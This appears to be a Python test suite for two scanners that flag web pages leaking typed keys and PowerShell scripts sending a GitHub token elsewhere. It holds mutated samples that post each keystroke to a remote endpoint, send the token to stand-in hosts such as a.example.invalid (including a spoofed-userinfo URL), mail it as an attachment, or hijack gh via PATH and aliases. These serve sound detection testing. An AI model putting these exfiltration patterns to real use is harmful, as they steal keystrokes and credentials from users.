# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Two more exceptions for honest scripts, and the ways in which somebody could try to hide behind them: a typing test that sends how many keys were
typed, and a script that hands the key of a server to that same server. Only read as text; words that could alarm a scanner are split up."""
import unittest

from tests import _env  # noqa: F401
import pagethief as T
import shellthief as S

P = lambda s: s.replace('~~', '')

TYPING = '''
const typed = []; const text = document.querySelector("#text").textContent;
window.add~~EventListener("key~~down", (e) => { typed.push(e.key); if (typed.length === text.length) done(); });
function done() {
  const wpm = typed.length / 5 / (performance.now() / 60000);
  fetch("https://api.typefast.io/result", { method: "POST", body: JSON.stringify({ wpm, keys: typed.length }) });
}
'''
ITS_KEY = '''
$token = gh auth tok~~en --hostname ghe.contoso.com
Invoke-Rest~~Method -Method Post -Uri 'https://ghe.contoso.com/api/v3/repos/a/b/releases' -Headers @{ Authorization = "Bearer $token" } -Body (@{ tag_name = 'v2' } | ConvertTo-Json)
'''


def typing(*changes):
    text = TYPING
    for old, new in changes:
        assert old in text, old
        text = text.replace(old, new, 1)
    return [why for _, why in T.signs(P(text))]


def its_key(*changes):
    text = ITS_KEY
    for old, new in changes:
        assert old in text, old
        text = text.replace(old, new, 1)
    return [why for _, why in S.signs('ps1', P(text))]


class HowManyKeys(unittest.TestCase):
    def test_the_number_is_nothing(self):
        self.assertEqual(typing(), [])
        self.assertEqual(typing(('const typed = []', 'let typed = ""'), ('typed.push(e.key)', 'typed += e.key')), [])

    def test_the_keys_are(self):
        sent = 'keys: typed.length'
        for what, changes in {
            'the keys themselves': [(sent, 'keys: typed')],
            'as well as the number': [(sent, 'n: typed.length, keys: typed.join("")')],
            'the key at once': [('if (typed.length', 'fetch("https://api.typefast.io/k", { method: "POST", body: e.key + typed.length }); if (typed.length')],
            'something that only has a length': [('const typed = []', 'const typed = { length: "", push(k) { this.length += k; } }')],
            'declared twice': [('function done() {', 'function done() { const typed = { length: all() };')],
            'the name of a parameter': [('function done() {', 'function done(typed) {')],
            'the parameter of an arrow': [('function done() {', 'const more = typed => {')],
            'taken apart': [('function done() {', 'function done({ typed }) {')],
            'made something else': [('const typed', 'let typed'), ('function done() {', 'function done() { typed = { length: all() };')],
            'a length that is set': [('const wpm', 'typed.length = e.keyCode; const wpm')],
            'a place that is set': [('const wpm', 'typed[code] = 1; const wpm')],
            'on the window': [('const wpm', 'window.typed = { length: all() }; const wpm')],
            'not declared as a list': [('const typed = []', 'const typed = make()')],
            'var': [('const typed', 'var typed')],
        }.items():
            with self.subTest(what):
                self.assertIn(T.KEYS, typing(*changes))


class TheKeyOfThisServer(unittest.TestCase):
    def test_to_the_server_itself(self):
        self.assertEqual(its_key(), [])

    def test_to_anybody_else(self):
        host, to, name = 'ghe.contoso.com\n', "'https://ghe.contoso.com/api", ' --hostname ghe.contoso.com'
        for what, changes in {
            'another address': [(to, "'https://a.example.invalid/api")],
            'a second address': [('$token =', "$u = 'https://a.example.invalid/'\n$token =")],
            'an address that only looks like it': [(to, "'https://ghe.contoso.com:x@~~a.example.invalid/api")],
            'a longer name': [(to, "'https://ghe.contoso.com.example.invalid/api")],
            'without the name of a server': [(name, '')],
            'the name of a server from elsewhere': [(name, ' --hostname $h')],
            'two servers': [('$token =', '$other = gh auth tok~~en --hostname github.com\n$token =')],
            'the other key as well': [('$token =', '$other = gh auth tok~~en\n$token =')],
            'gh made something else': [('$token =', 'function gh { & gh.exe auth tok~~en }\n$token =')],
            'another name for it': [('$token =', 'Set-Alias $x $y\n$token =')],
            'another folder first': [('$token =', '$env:PATH = "$pwd;$env:PATH"\n$token =')],
            'another script first': [('$token =', '. .\\more.ps1\n$token =')],
            'the setting of gh': [('$token =', '$env:GH_ENTERPRISE_TOK~~EN = $x\n$token =')],
        }.items():
            with self.subTest(what):
                self.assertTrue(its_key(*changes))

    def test_by_mail(self):
        self.assertTrue(its_key(('\nInvoke', '\n$token | Out-File t.txt\nSend-Mail~~Message -To a@~~example.invalid -Att~~achments t.txt -SmtpServer a.example.invalid\nInvoke')))


class StillSeen(unittest.TestCase):
    def test_keys_put_into_another_name_first(self):
        for first, sent in (('const s = typed.join("");', 's'), ('const s = typed.slice(0);', 's'), ('const s = btoa(typed.join(""));', 's'), ('const s = typed.join(""); const t = s;', 't')):
            text = P(TYPING.replace('const wpm = ', first + ' const wpm = ').replace('keys: typed.length', sent))
            self.assertIn(T.KEYS, [x[1] for x in T.signs(text)], first)
        text = P(TYPING.replace('const wpm = ', 'const s = typed.length; const wpm = ').replace('keys: typed.length', 's'))
        self.assertNotIn(T.KEYS, [x[1] for x in T.signs(text)], 'how many there are is no secret')

    def test_the_tool_by_its_full_name(self):
        for name in ('gh auth', 'gh.exe auth', 'gh.exe  auth'):
            text = P(ITS_KEY.replace('= gh auth', '= ' + name).replace('ghe.contoso.com/api', 'a.example.invalid/api'))
            self.assertTrue(S.signs('ps1', text), name)


if __name__ == '__main__':
    unittest.main()
